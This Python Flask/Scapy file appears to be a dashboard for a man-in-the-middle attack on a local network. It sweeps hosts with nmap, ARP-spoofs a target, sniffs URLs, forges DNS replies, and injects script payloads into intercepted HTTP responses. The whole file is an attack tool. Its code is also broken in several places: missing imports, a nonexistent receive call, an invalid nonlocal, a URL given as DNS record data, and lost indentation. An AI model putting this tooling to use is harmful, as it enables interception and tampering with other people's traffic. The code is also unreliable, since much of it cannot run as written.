from flask import Flask, render_template, request, jsonify
from flask_socketio import SocketIO, emit
from scapy.all import ARP, Ether, srp, send, conf
import nmap
import netfilterqueue
import os
import threading
import time

app = Flask(__name__)
socketio = SocketIO(app)

# Enable IP forwarding
os.system("echo 1 > /proc/sys/net/ipv4/ip_forward")

# Network discovery variables
network = "192.168.1.0/24"
targets = []

# Traffic interception variables
interface = "eth0"
target_ip = "192.168.1.100"

# Traffic manipulation variables
redirect_url = "http://example.com"
message = "Custom message"

# Remote notification variables
notification_message = "Alert!"

# Dashboard variables
target_table = []
action_panel = {"redirect_url": "", "message": ""}
arp_spoofing_active = False

# Network discovery and identity active scanning
def network_discovery():
 global targets
 nm = nmap.PortScanner()
 nm.scan(hosts=network, arguments="nmap -sP")
 targets = [(x, nm[x]['addresses']['mac']) for x in nm.all_hosts()]

# ARP spoofing engine
def arp_spoof():
 global arp_spoofing_active
 while arp_spoofing_active:
 send(ARP(op=2, psrc=target_ip, pdst=targets[0][0]))
 send(ARP(op=2, psrc=targets[0][0], pdst=target_ip))
 time.sleep(2)

# URL sniffing
def url_sniffing():
 while True:
 packet = socketio.receive()
 if packet.haslayer(HTTPRequest):
 url = packet[HTTPRequest].Host.decode() + packet[HTTPRequest].Path.decode()
 socketio.emit('url', {'url': url})
 time.sleep(1)

# DNS redirector
def dns_redirector():
 def process_packet(packet):
 nonlocal redirect_url
 scapy_packet = IP(packet)
 if scapy_packet.haslayer(DNSQR) and redirect_url:
 scapy_packet[DNS].an = DNSRR(rrname=scapy_packet[DNSQR].qname, type='A', rdata=redirect_url)
 scapy_packet[DNS].ancount = 1
 del scapy_packet[IP].chksum
 del scapy_packet[UDP].chksum
 packet.set_payload(bytes(scapy_packet))
 packet.accept()
 queue = netfilterqueue.NetfilterQueue()
 queue.bind(0, process_packet)

# Payload injection
def payload_injection():
 while True:
 packet = socketio.receive()
 if packet.haslayer(HTTPResponse):
 payload = b'<script>alert("Custom payload!");</script>'
 packet[Raw].load += payload
 socketio.emit('payload', {'payload': payload.decode()})
 time.sleep(1)

# HTML injection
def html_injection():
 while True:
 packet = socketio.receive()
 if packet.haslayer(HTTPResponse):
 payload = f'<script>alert("{notification_message}");</script>'
 packet[Raw].load += payload.encode()
 socketio.emit('html', {'html': payload})
 time.sleep(1)

# System messaging
def system_messaging():
 while True:
 # Implement system messaging logic here
 time.sleep(1)

# Dashboard routes
@app.route("/")
def dashboard():
 global target_table, action_panel, arp_spoofing_active
 return render_template("dashboard.html", target_table=target_table, action_panel=action_panel, arp_spoofing_active=arp_spoofing_active)

@app.route("/start_spoofing", methods=["POST"])
def start_spoofing():
 global arp_spoofing_active
 arp_spoofing_active = True
 threading.Thread(target=arp_spoof).start()
 return jsonify({"status": "Spoofing started"})

@app.route("/stop_spoofing", methods=["POST"])
def stop_spoofing():
 global arp_spoofing_active
 arp_spoofing_active = False
 return jsonify({"status": "Spoofing stopped"})

@app.route("/update_action_panel", methods=["POST"])
def update_action_panel():
 global action_panel
 action_panel["redirect_url"] = request.form["redirect_url"]
 action_panel["message"] = request.form["message"]
 return jsonify({"status": "Action panel updated"})

# Socket.io events
@socketio.on("connect")
def handle_connect():
 network_discovery()
 socketio.emit("target_table", {"target_table": target_table})

@socketio.on("disconnect")
def handle_disconnect():
 pass

if __name__ == "__main__":
 threading.Thread(target=url_sniffing).start()
 threading.Thread(target=dns_redirector).start()
 threading.Thread(target=payload_injection).start()
 threading.Thread(target=html_injection).start()
 threading.Thread(target=system_messaging).start()
 socketio.run(app, host="0.0.0.0", port=5000)
